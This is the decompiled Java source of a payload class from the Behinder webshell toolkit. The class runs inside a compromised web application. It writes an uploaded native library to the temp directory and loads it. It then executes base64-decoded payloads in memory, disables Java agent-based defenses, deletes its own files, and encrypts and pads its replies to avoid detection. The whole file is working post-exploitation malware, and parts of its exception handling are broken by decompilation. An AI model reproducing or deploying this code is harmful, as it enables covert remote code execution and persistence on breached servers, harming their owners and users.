/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 */
package net.rebeyond.behinder.payload.java;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.lang.reflect.Method;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Random;
import java.util.UUID;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;

public class LoadNativeLibrary
implements Runnable {
    public static String whatever;
    public static String action;
    public static String fileContent;
    public static String payload;
    public static String filePath;
    public static String uploadLibPath;
    private Object Request;
    private Object Response;
    private Object Session;
    private String nativeLibPath;

    /*
     * WARNING - Removed try catching itself - possible behaviour change.
     * Loose catch block
     */
    public boolean equals(Object obj) {
        block10: {
            HashMap<String, String> result = new HashMap<String, String>();
            this.fillContext(obj);
            String libraryPath = this.loadLibrary(LoadNativeLibrary.getFileData(uploadLibPath));
            new Thread(new LoadNativeLibrary(libraryPath)).start();
            result.put("status", "success");
            result.put("msg", "Payload\u52a0\u8f7d\u6210\u529f");
            try {
                Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                Method write = so.getClass().getMethod("write", byte[].class);
                write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
            } catch (Exception so) {}
            break block10;
            catch (Exception e) {
                try {
                    result.put("status", "fail");
                    result.put("msg", "Payload\u52a0\u8f7d\u9519\u8bef\uff1a" + e.getMessage());
                } catch (Throwable throwable) {
                    try {
                        Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                        Method write = so.getClass().getMethod("write", byte[].class);
                        write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                        so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                        so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                    } catch (Exception exception) {
                        // empty catch block
                    }
                    throw throwable;
                }
                try {
                    Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write = so.getClass().getMethod("write", byte[].class);
                    write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                    so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                    so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                } catch (Exception exception) {}
            }
        }
        return true;
    }

    private boolean isWindows() {
        return System.getProperty("os.name").toLowerCase().indexOf("windows") >= 0;
    }

    public String loadLibrary(byte[] fileContent) throws Exception {
        List<String> libs;
        String libSuffix = System.getProperty("os.name").toLowerCase().indexOf("windows") >= 0 ? ".dll" : ".so";
        String libPrefix = UUID.randomUUID().toString();
        String tempDir = System.getProperty("java.io.tmpdir");
        File library = new File(tempDir + File.separator + libPrefix + libSuffix);
        library.deleteOnExit();
        if (this.sessionGetAttribute(this.Session, "nativeLibs") == null) {
            libs = new ArrayList<String>();
            libs.add(library.getAbsolutePath());
            this.sessionSetAttribute(this.Session, "nativeLibs", libs);
        } else {
            libs = (List)this.sessionGetAttribute(this.Session, "nativeLibs");
            for (String libPath : libs) {
                new File(libPath).delete();
            }
            libs.add(library.getAbsolutePath());
        }
        FileOutputStream output = new FileOutputStream(library, false);
        output.write(fileContent);
        output.flush();
        output.close();
        System.load(library.getAbsolutePath());
        return library.getAbsolutePath();
    }

    public String loadLibrary(String libraryPath) throws Exception {
        File library = new File(libraryPath);
        library.deleteOnExit();
        if (this.sessionGetAttribute(this.Session, "nativeLibs") == null) {
            ArrayList<String> libs = new ArrayList<String>();
            libs.add(library.getAbsolutePath());
            this.sessionSetAttribute(this.Session, "nativeLibs", libs);
        } else {
            List libs = (List)this.sessionGetAttribute(this.Session, "nativeLibs");
            for (String libPath : libs) {
                new File(libPath).delete();
            }
            libs.add(library.getAbsolutePath());
        }
        System.load(library.getAbsolutePath());
        return library.getAbsolutePath();
    }

    public void execute(byte[] payload) {
    }

    public LoadNativeLibrary() {
    }

    public LoadNativeLibrary(String nativeLibPath) {
        this.nativeLibPath = nativeLibPath;
    }

    @Override
    public void run() {
        try {
            if (action.equals("freeFile")) {
                File libFile = new File(filePath);
                String libFileName = libFile.getName();
                this.freeFile(libFileName);
                Thread.sleep(500L);
                libFile.delete();
            } else if (action.equals("execute")) {
                this.load(this.base64decode(payload));
            } else if (action.equals("antiAgent")) {
                this.antiAgent();
            }
        } catch (Exception e) {
            e.printStackTrace();
        } finally {
            if (this.isWindows()) {
                this.selfUnload(this.nativeLibPath);
            }
            try {
                Thread.sleep(500L);
            } catch (InterruptedException interruptedException) {}
            new File(this.nativeLibPath).delete();
        }
    }

    public native void inject(byte[] var1);

    public native int load(byte[] var1);

    public native void freeFile(String var1);

    public native void selfUnload(String var1);

    public native void antiAgent();

    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, "AES");
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(encrypted);
        bos.write(this.getMagic());
        return bos.toByteArray();
    }

    private String buildJson(Map<String, String> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version2 = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                Object Encoder2;
                Class<?> Base642;
                if (version2.compareTo("1.9") >= 0) {
                    this.getClass();
                    Base642 = Class.forName("java.util.Base64");
                    Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
                    value = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{value.getBytes("UTF-8")});
                } else {
                    this.getClass();
                    Base642 = Class.forName("sun.misc.BASE64Encoder");
                    Encoder2 = Base642.newInstance();
                    value = (String)Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, new Object[]{value.getBytes("UTF-8")});
                    value = value.replace("\n", "").replace("\r", "");
                }
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    private String base64encode(String clearText) throws Exception {
        String result = "";
        String version2 = System.getProperty("java.version");
        if (version2.compareTo("1.9") >= 0) {
            this.getClass();
            Class<?> Base642 = Class.forName("java.util.Base64");
            Object Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
            result = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{clearText.getBytes("UTF-8")});
        } else {
            this.getClass();
            Class<?> Base643 = Class.forName("sun.misc.BASE64Encoder");
            Object Encoder3 = Base643.newInstance();
            result = (String)Encoder3.getClass().getMethod("encode", byte[].class).invoke(Encoder3, new Object[]{clearText.getBytes("UTF-8")});
            result = result.replace("\n", "").replace("\r", "");
        }
        return result;
    }

    private byte[] base64decode(String base64Text) throws Exception {
        byte[] result;
        String version2 = System.getProperty("java.version");
        if (version2.compareTo("1.9") >= 0) {
            this.getClass();
            Class<?> Base642 = Class.forName("java.util.Base64");
            Object Decoder2 = Base642.getMethod("getDecoder", null).invoke(Base642, null);
            result = (byte[])Decoder2.getClass().getMethod("decode", String.class).invoke(Decoder2, base64Text);
        } else {
            this.getClass();
            Class<?> Base643 = Class.forName("sun.misc.BASE64Decoder");
            Object Decoder3 = Base643.newInstance();
            result = (byte[])Decoder3.getClass().getMethod("decodeBuffer", String.class).invoke(Decoder3, base64Text);
        }
        return result;
    }

    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map objMap = (Map)obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception exception) {
            // empty catch block
        }
    }

    public static byte[] getFileData(String filePath) throws Exception {
        byte[] fileContent = new byte[]{};
        FileInputStream fis = new FileInputStream(new File(filePath));
        byte[] buffer = new byte[10240000];
        int length = 0;
        while ((length = fis.read(buffer)) > 0) {
            fileContent = LoadNativeLibrary.mergeBytes(fileContent, Arrays.copyOfRange(buffer, 0, length));
        }
        fis.close();
        return fileContent;
    }

    public static byte[] mergeBytes(byte[] a, byte[] b) throws Exception {
        ByteArrayOutputStream output = new ByteArrayOutputStream();
        output.write(a);
        output.write(b);
        return output.toByteArray();
    }

    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; ++i) {
            buf[i] = (byte)random.nextInt(256);
        }
        return buf;
    }
}

